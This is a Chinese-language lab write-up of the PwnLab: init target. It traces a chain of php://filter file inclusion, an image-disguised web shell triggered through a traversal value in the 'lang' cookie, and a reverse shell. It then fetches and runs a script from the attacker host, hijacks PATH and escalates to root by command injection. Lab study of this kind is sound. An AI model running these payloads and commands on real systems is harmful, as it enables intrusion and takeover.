---
slug: pwnlab-init-security-review
format: essay
lang: zh-CN
author: Zoran
maturity: growing
draft: false
publication: approved
title: "PwnLab: init 复盘"
description: 上传接口检查了后缀、文件头和 MIME，包含语句只检查路径能不能拼出来。沿着 php://filter 读源码、Cookie 里的 lang 字段和两个 setuid 程序，从 www-data 一路走到 root。
date: 2024-10-20
tags:
  - CISP-PTE
  - Web 安全
  - 靶场
  - 文件包含
  - 文件上传
  - 提权
updated: 2026-12-30
---

一个上传接口只收图片，一个包含语句会自动补上 `.php`。两个功能单独看都没有问题，连起来就是一条从上传到 root 的路径。

靶机地址是 `192.168.100.166`，攻击机是 `192.168.100.134`。上传接口有四道检查，图片马照样传了上去；首页的 `page` 参数不能执行代码，但 Cookie 里的 `lang` 字段可以。拿到 shell 之后，两个 setuid 程序又分别交出了 `mike` 和 `root`。

## 0x01 目标发现与端口扫描

靶机 IP 未知，先用 `netdiscover` 在网段里找存活主机。

```bash
netdiscover
```

![netdiscover 的扫描结果。列表里出现了 192.168.100.166，也就是后面所有操作的靶机。](https://e5d9f02.webp.fi/studio/v1/74025008-3857-4bb7-bfae-95ac5042e2a0.jpg)

拿到 IP 后做端口扫描。

```bash
nmap -p- -A 192.168.100.166
```

![nmap 的扫描结果。开放端口有 80、111 和 3306，Web 标题是 PwnLab Intranet Image Hosting，MySQL 版本是 5.5.47。](https://e5d9f02.webp.fi/studio/v1/013a0c49-70f4-4a90-bf51-493337b1d502.jpg)

80 端口跑着 Apache，111 是 rpcbind，3306 是 MySQL。数据库端口直接对外开着，这一点后面会用到。

## 0x02 上传要登录，先扫目录

首页有三个入口：主页、登录和上传。直接点上传，页面拒绝访问。

![直接访问上传页面的结果。地址是 ?page=upload，页面只显示一句 You must be log in.。](https://e5d9f02.webp.fi/studio/v1/29350527-7b11-4911-b759-6733efd6db22.jpg)

上传不是未授权就能用的功能，需要先有账号密码。登录页和上传页都有参数，先记下这两处可能有文件包含。

扫一下目录，看有哪些文件可以包含。

```bash
python3 dirsearch.py -u http://192.168.100.166/ -e .php
```

![dirsearch 的扫描结果。扫到了 /config.php、/index.php、/upload.php 和 /upload 目录。](https://e5d9f02.webp.fi/studio/v1/1742fb0f-e240-4abd-89f4-3c753cd6c3e8.jpg)

有 `upload` 目录、`upload.php`、`config.php` 和 `index.php`。

## 0x03 用 php://filter 读 config.php

首页的地址带一个 `page` 参数，这正是猜测的包含点。`php://filter` 可以在打开文件时挂上过滤器，把源码编码成 base64 再输出，这样 PHP 不会执行它。

```http
http://192.168.100.166/?page=php://filter/convert.base64-encode/resource=config.php    （错误）
http://192.168.100.166/?page=php://filter/convert.base64-encode/resource=config        （正确）
```

第一条不带输出，第二条有。区别在 `resource` 后面有没有写 `.php`。

![读取 config.php 的页面。地址里 resource=config，页面把整段 base64 文本显示出来。](https://e5d9f02.webp.fi/studio/v1/427824cc-5ffd-499c-bfb9-41243cca3c17.jpg)

![base64 解码工具。上面是 config.php 的编码文本，下面是解码结果：服务器地址、数据库账号、密码和数据库名 Users。](https://e5d9f02.webp.fi/studio/v1/09968f50-db6a-4eca-ac2c-5e1e3a63cda9.jpg)

原因在首页的源码里：它执行的是 `include($_GET['page'].".php")`，会自动补一个 `.php` 后缀。所以 `resource=config.php` 实际去找的是 `config.php.php`，文件不存在；`resource=config` 才对应磁盘上的 `config.php`。

> `php://filter` 属于流包装器（stream wrapper），它读取的是经过过滤器处理后的数据。[PHP 对 php://filter 的说明](https://www.php.net/manual/en/wrappers.php.php)

把 base64 解码，得到 `config.php` 的内容。文件里只有四个变量，数据库名是 `Users`。

```php
<?php
$server = "localhost";
$username = "root";
$password = "H4u%QJj99";
$database = "Users";
?>
```

## 0x04 数据库里的三组账号

3306 端口对外开放，用 `config.php` 里的账号密码直接连上去。

![数据库管理工具里的 users 表。三行记录的 pass 字段都是 base64 字符串。](https://e5d9f02.webp.fi/studio/v1/2875c134-ee92-4e3b-ba1b-cfc8102883f5.jpg)

| user | pass               | base64 解码后 |
| ---- | ------------------ | ------------- |
| kent | Sld6WHVCSkpOeQ==   | JWzXuBJJNy    |
| mike | U0lmZHNURW42SQ==   | SIfdsTEn6I    |
| kane | aVN2NVltMkdSbw==   | iSv5Ym2GRo    |

三组账号的密码都是 base64 编码，解码之后就是明文。有了账号密码，就能登录上传页面。

## 0x05 读 upload.php：四道检查

上传功能不是任意文件上传。既然有文件包含，可以先把 `upload.php` 的源码读出来，看它限制了什么。

```http
http://192.168.100.166/?page=php://filter/convert.base64-encode/resource=upload
```

![读取 upload.php 的页面。页面显示了整段 base64 文本，解码后就是上传接口的源码。](https://e5d9f02.webp.fi/studio/v1/80a8b6c3-1722-4c35-9754-45d42919a197.jpg)

源码里对上传文件有四道检查。

| 检查 | 代码 | 作用 |
| --- | --- | --- |
| 后缀白名单 | `in_array($file_ext, $whitelist)` | 只允许 `.jpg`、`.jpeg`、`.gif`、`.png` |
| MIME 类型 | `strpos($filetype, 'image')` | `Content-Type` 里要有 `image` |
| 图片信息 | `getimagesize()` | 读出的 `mime` 必须是 gif、jpeg 或 png |
| 斜杠数量 | `substr_count($filetype, '/') > 1` | 防止伪造带路径的类型值 |

文件通过检查后会被改名，保存到 `upload/` 目录。

```php
$uploadfile = $uploaddir . md5(basename($_FILES['file']['name'])).$file_ext;
```

新文件名是原文件名的 md5 值加上原后缀。

```php
<?php
session_start();
if (!isset($_SESSION['user'])) { die('You must be log in.'); }
?>
<html>
<body>
<form action='' method='post' enctype='multipart/form-data'>
<input type='file' name='file' id='file' />
<input type='submit' name='submit' value='Upload'/>
</form>
</body>
</html>
<?php
if(isset($_POST['submit'])) {
if ($_FILES['file']['error'] <= 0) {
$filename = $_FILES['file']['name'];
$filetype = $_FILES['file']['type'];
$uploaddir = 'upload/';
$file_ext = strrchr($filename, '.');
$imageinfo = getimagesize($_FILES['file']['tmp_name']);
$whitelist = array(".jpg",".jpeg",".gif",".png");
if (!(in_array($file_ext, $whitelist))) {
die('Not allowed extension, please upload images only.');
}
if(strpos($filetype,'image') === false) {
die('Error 001');
}
if($imageinfo['mime'] != 'image/gif' && $imageinfo['mime'] != 'image/jpeg' && $imageinfo['mime'] != 'image/jpg'&& $imageinfo['mime'] != 'image/png') {
die('Error 002');
}
if(substr_count($filetype, '/')>1){
die('Error 003');
}
$uploadfile = $uploaddir . md5(basename($_FILES['file']['name'])).$file_ext;
if (move_uploaded_file($_FILES['file']['tmp_name'], $uploadfile)) {
echo "<img src=\"".$uploadfile."\"><br />";
} else {
die('Error 4');
}
}
}
}
?>
```

## 0x06 图片马与上传

四道检查都在看「这是不是一张图片」，没有检查文件里是否夹带了 PHP 代码。把反弹 shell 的脚本加上 GIF 文件头，另存为 `.gif`，`getimagesize()` 就能把它当成图片。

![上传表单。文件选择框里选中了 shell.gif。](https://e5d9f02.webp.fi/studio/v1/e2c8ba27-3630-4504-937e-b976b059cf10.jpg)

上传成功，页面回显了图片的地址。

![上传结果页面。开发者工具里能看到 img 标签的 src 是 upload/f3035846cc279a1aff73b7c2c25367b9.gif。](https://e5d9f02.webp.fi/studio/v1/0909f6da-24b8-4566-8ce2-6a3451845d59.jpg)

`f3035846cc279a1aff73b7c2c25367b9` 正是 `shell.gif` 的 md5 值，和源码里的改名逻辑对得上。

## 0x07 找到能执行包含的位置：Cookie 里的 lang

图片马传上去了，还需要一个能把它当 PHP 执行的地方。首页的 `page` 参数不行，它会补 `.php`，图片马会被当成 `xxx.gif.php`。去读首页的源码。

```http
http://192.168.100.166/?page=php://filter/convert.base64-encode/resource=index
```

![读取 index.php 的页面。地址里 resource=index，页面在 PWNLAB 标志下面显示了整段 base64 文本。](https://e5d9f02.webp.fi/studio/v1/41ab15c1-afeb-45a9-8b4f-82355f17f343.jpg)

```php
<?php
//Multilingual. Not implemented yet.
//set cookie("lang","en.lang.php");
if (isset($_COOKIE['lang']))
{
include("lang/".$_COOKIE['lang']);
}
// Not implemented yet.
?>
<html>
<head>
<title>Pwn Lab Intranet Image Hosting</title>
</head>
<body>
<center>
<img src="images/pwnlab.png"><br />
[ <a href="/">Home</a> ] [ <a href="?page=login">Login</a> ] [ <a href="?page=upload">Upload</a> ]
<hr /><br />
<?php
if (isset($_GET['page']))
{
include($_GET['page'].".php");
}
else
{
echo "Use this server to upload and share image files inside the intranet";
}
?>
</center>
</body>
</html>
```

首页里有两处包含。`page` 参数会补 `.php`，`Cookie` 里的 `lang` 不会，它直接拼在 `lang/` 后面。注释里写着多语言功能还没实现，这个字段本来是为 `en.lang.php` 这类文件名准备的，但 `lang` 的值完全由请求方决定。

```text
lang=../upload/f3035846cc279a1aff73b7c2c25367b9.gif
```

拼出来是 `lang/../upload/f3035846cc279a1aff73b7c2c25367b9.gif`，`..` 把目录退到网站根，正好落在上传目录里的图片马上。

## 0x08 触发包含，拿到 shell

先在攻击机上监听端口。

```bash
nc -lvp 10086
```

![攻击机上监听 10086 端口的终端。命令是 nc -lvp 10086，输出显示正在监听任意地址的 10086 端口。](https://e5d9f02.webp.fi/studio/v1/0ffe6a5f-e3a3-422e-a88c-15e5dcc5a73f.jpg)

登录之后截获 upload 页面的请求，在 Cookie 里加上 `lang` 字段。

![Burp 拦截的请求。请求是 POST /?page=upload，Cookie 一行写着 lang=../upload/f3035846cc279a1aff73b7c2c25367b9.gif。](https://e5d9f02.webp.fi/studio/v1/8593e066-4287-44f0-b14d-956a4728dc3c.jpg)

请求发出后，图片马被 `include` 当成 PHP 执行，攻击机收到连接。

![攻击机收到 shell 的终端。连接来自 192.168.100.166，id 显示 uid=33(www-data)。](https://e5d9f02.webp.fi/studio/v1/769199cb-f277-481b-b3e6-47a6f0516342.jpg)

拿到的 shell 是 `/bin/sh`，没有交互环境。换成 bash 会好用很多。

```bash
python -c 'import pty; pty.spawn("/bin/bash")'
```

![换成交互式 shell 的终端。执行 python -c 之后，提示符变成 www-data@pwnlab。](https://e5d9f02.webp.fi/studio/v1/99c47e58-3d9b-4871-9dd2-b09cd8d4770a.jpg)

## 0x09 提权到 kane

当前用户是 `www-data`，权限很低。数据库里的三组账号可以试一下，`kane` 的密码能登录。

```bash
su kane
iSv5Ym2GRo
```

![切换到 kane 的终端。su kane 之后输入密码，提示符变成 kane@pwnlab。](https://e5d9f02.webp.fi/studio/v1/8e99c5d8-e95c-42a1-81ec-968fc2de7dc8.jpg)

接下来找提权路径。先在攻击机上起一个 HTTP 服务。

```bash
python2 -m SimpleHTTPServer
```

![攻击机上启动 SimpleHTTPServer。服务监听 0.0.0.0 的 8000 端口。](https://e5d9f02.webp.fi/studio/v1/79e26b78-08e2-4483-abd7-a1a97e44c62c.jpg)

在 `kane` 的家目录里下载脚本，权限不够。

```bash
wget http://192.168.100.134:8000/LinEnum.sh
```

![下载脚本失败的终端。wget 连接成功，但提示 Permission denied，文件写不进当前目录。](https://e5d9f02.webp.fi/studio/v1/97ab4a57-d8e8-496e-849d-63abb44aac1f.jpg)

找一个有写权限的目录。

```bash
find / -type d \( -perm -002 -o -perm -020 \) -ls
```

![find 的输出。列表里有 /bin 和 /tmp 这类全局可写目录，/tmp 可以用来放脚本。](https://e5d9f02.webp.fi/studio/v1/68b8df87-1060-446e-8f13-41eecb9a3cde.jpg)

换到 `/tmp` 重新下载并执行。

```bash
cd /tmp
wget http://192.168.100.134:8000/LinEnum.sh
chmod 777 LinEnum.sh
./LinEnum.sh
```

![在 /tmp 下载脚本的终端。文件保存成功，大小 46631 字节，随后执行 chmod 777。](https://e5d9f02.webp.fi/studio/v1/f10d2036-7134-4a05-aa8e-6460b00b0450.jpg)

脚本跑完没有给出可用的提权线索。

![LinEnum 扫描结束前的输出。列出 /etc 下的配置文件和 /var/mail，末尾是 SCAN COMPLETE。](https://e5d9f02.webp.fi/studio/v1/b5a6744d-d4ac-44fa-9010-39f12ad915c2.jpg)

## 0x0a 从 kane 到 mike：环境变量劫持

脚本没有结果，线索在各个用户的家目录里。

![在 /home 下查看各用户目录。/home 里有 john、kane、kent 和 mike 四个目录，kane 的家目录里有一个 msgmike。](https://e5d9f02.webp.fi/studio/v1/bf235ce8-f8e3-40cf-ade2-2f412003c9a8.jpg)

`kane` 的家目录里有一个 `msgmike`。执行它，输出是一行报错。

![执行 msgmike 的终端。输出是 cat: /home/mike/msg.txt: No such file or directory。](https://e5d9f02.webp.fi/studio/v1/d4c15b46-3360-42ca-9586-00bc00d015fd.jpg)

报错说明 `msgmike` 调用了 `cat`，读的是 `/home/mike/msg.txt`，而当前用户 `kane` 没有权限读 `mike` 的文件。用 `strings` 看程序里的字符串。

```bash
strings msgmike
```

![strings msgmike 的输出。字符串里有一行 cat /home/mike/msg.txt，cat 前面没有路径。](https://e5d9f02.webp.fi/studio/v1/fd1011c0-f3ae-423d-b26f-36dbe31d11ca.jpg)

`cat` 没有写完整路径，程序会按当前用户的 `PATH` 去查找。`msgmike` 属于 `mike`，执行时的身份也是 `mike`。所以只要让 `PATH` 先命中一个自己写的 `cat`，就能以 `mike` 的身份执行命令。

先看当前的 `PATH`。

```bash
echo $PATH
```

![echo $PATH 的输出。当前 PATH 是 /usr/local/bin:/usr/bin:/bin:/usr/local/games:/usr/games。](https://e5d9f02.webp.fi/studio/v1/d815158c-e668-4f15-a1b3-a8786070b352.jpg)

在 `kane` 的家目录里放一个同名的 `cat`，内容是 `/bin/bash`，再把 `PATH` 改成这个目录。

```bash
echo "/bin/bash" > cat
chmod 777 cat
export PATH=/home/kane
./msgmike
```

![提权到 mike 的终端。执行 ./msgmike 后进入 mike 的 shell，dircolors 和 ls 都提示 command not found，提示符变成 mike@pwnlab。](https://e5d9f02.webp.fi/studio/v1/d572af8b-1637-4942-b12b-bc3f5acffc0c.jpg)

`msgmike` 调用 `cat` 时命中了家目录里的那个文件，`/bin/bash` 以 `mike` 的身份启动。`dircolors` 和 `ls` 都找不到，正是因为 `PATH` 里已经没有系统目录了。

先把 `PATH` 恢复，否则常用的命令都用不了。

```bash
export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
```

![恢复 PATH 之后的终端。PATH 被改回系统默认的六个目录。](https://e5d9f02.webp.fi/studio/v1/2c58d72e-6e1e-4333-a80c-26348a367395.jpg)

## 0x0b 从 mike 到 root：msg2root 命令注入

`mike` 的家目录里还有一个 `msg2root`。

![mike 家目录的列表。msg2root 的属主是 root，权限是 -rwsr-sr-x，带 setuid 位。](https://e5d9f02.webp.fi/studio/v1/840015c1-21d6-4ca2-abdc-072e0ac16e66.jpg)

`msg2root` 的属主是 `root`，权限位里有 `s`，说明它会以 `root` 的身份执行。运行它，程序要求输入一条给 root 的留言。

这个程序把用户输入交给 `/bin/echo`，再追加到 `/root/messages.txt`。输入没有经过过滤，所以可以在留言后面接一条命令。

```text
hello && /bin/sh
```

![执行 msg2root 的终端。输入 hello && /bin/sh 之后进入 root shell，id 显示 uid=1002(mike)、euid=0(root)。](https://e5d9f02.webp.fi/studio/v1/a9117cbe-442e-4929-b532-5b7b1f66bb7d.jpg)

`&&` 前面的 `echo` 正常输出 `hello`，后面的 `/bin/sh` 以 `root` 身份启动。`id` 里的 `uid` 还是 `mike`，`euid` 已经是 0。

最后一个 flag 在 `/root` 目录下。

![root 目录下的终端。ls -alt 列出 flag.txt，cat flag.txt 输出了 flag。](https://e5d9f02.webp.fi/studio/v1/c2a78e85-2b41-440d-bb86-f0271812b135.jpg)

上传接口的四道检查都在确认「这是一张图片」，没有检查图片里有没有代码。包含语句只确认「这个路径能不能拼出来」，没有确认「这个文件是不是该被 PHP 解析」。两个功能各自都按设计工作，组合起来就是一条从上传到 root 的完整路径。
